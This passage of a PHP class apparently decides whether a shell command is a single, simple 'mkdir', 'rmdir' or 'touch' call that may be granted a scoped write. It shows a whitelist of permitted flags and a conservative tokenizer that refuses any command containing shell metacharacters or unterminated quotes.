     * absent: it takes a path, and its `=`-attached form would hide that path
     * inside a token this loop treats as a flag.
     *
     * @var array<string, string[]>
     */
    private const SCOPED_WRITE_LONG_FLAGS = [
        'mkdir' => ['--parents', '--verbose'],
        'rmdir' => ['--parents', '--verbose'],
        'touch' => [],
    ];

    /**
     * Split a command line into words the way a shell would, but ONLY when the
     * line is unambiguously a single simple command.
     *
     * Returns null — meaning "not a single scoped command, do not grant" — when
     * an unquoted {@see SHELL_METACHARS} character appears, when a
     * {@see DOUBLE_QUOTE_ACTIVE_CHARS} character appears inside double quotes, or
     * when a quote is left unterminated. Otherwise returns the words with their
     * quotes removed.
     *
     * NOT A COPY OF {@see ShellWords}, checked when the lexers were audited for
     * duplication (CC4-3, 2026-11-22). Its job is to REFUSE: it grants a write,
     * so it rejects `\`, `!`, `{`, `}` and every operator outright, where
     * ShellWords decodes or splits on them for callers that deny. Its words
     * also differ on purpose: a `#` is a literal path byte here (`mkdir #x`
     * names `#x`), where ShellWords reads a comment and drops it. Rebuilding
     * this on ShellWords would either change those answers or need a second
     * quote scanner anyway to see the refused bytes ShellWords consumes.
     *
     * @return string[]|null
     */
    private function tokenizeSingleCommand(string $command): ?array
    {
        $tokens = [];
        $current = '';
        $inWord = false;
        $quote = null;
        $length = strlen($command);

        for ($i = 0; $i < $length; ++$i) {
            $char = $command[$i];

            if ($quote === "'") {
                if ($char === "'") {
                    $quote = null;
                    continue;
                }
                $current .= $char;
                continue;
            }

            if ($quote === '"') {
                if ($char === '"') {
                    $quote = null;
                    continue;
                }
                if (str_contains(self::DOUBLE_QUOTE_ACTIVE_CHARS, $char)) {
                    return null;
                }
                $current .= $char;
                continue;
            }

            if ($char === "'" || $char === '"') {
                $quote = $char;
                $inWord = true;
                continue;
            }

            if ($char === ' ' || $char === "\t") {
                if ($inWord) {
                    $tokens[] = $current;
                    $current = '';
                    $inWord = false;
                }
                continue;
            }

            if (str_contains(self::SHELL_METACHARS, $char)) {
                return null;
            }

            $current .= $char;
            $inWord = true;
        }

        // An unterminated quote means the tokenization above is a guess.
        if ($quote !== null) {
            return null;
        }

        if ($inWord) {
            $tokens[] = $current;
        }

        return $tokens;
    }

    /**
     * Is `$token` a flag this predicate is willing to skip over?
     *
     * @see SCOPED_WRITE_SHORT_FLAGS for why this is a whitelist rather than a
     *      "starts with a dash" test.
     */
    private function isPermittedScopedWriteFlag(string $command, string $token): bool
    {
        if (str_starts_with($token, '--')) {
            return in_array($token, self::SCOPED_WRITE_LONG_FLAGS[$command] ?? [], true);
        }

        $cluster = substr($token, 1);
        if ($cluster === '') {
            return false;
        }

        for ($i = 0, $length = strlen($cluster); $i < $length; ++$i) {
            if (!str_contains(self::SCOPED_WRITE_SHORT_FLAGS[$command] ?? '', $cluster[$i])) {
                return false;
            }
        }

        return true;
    }
}
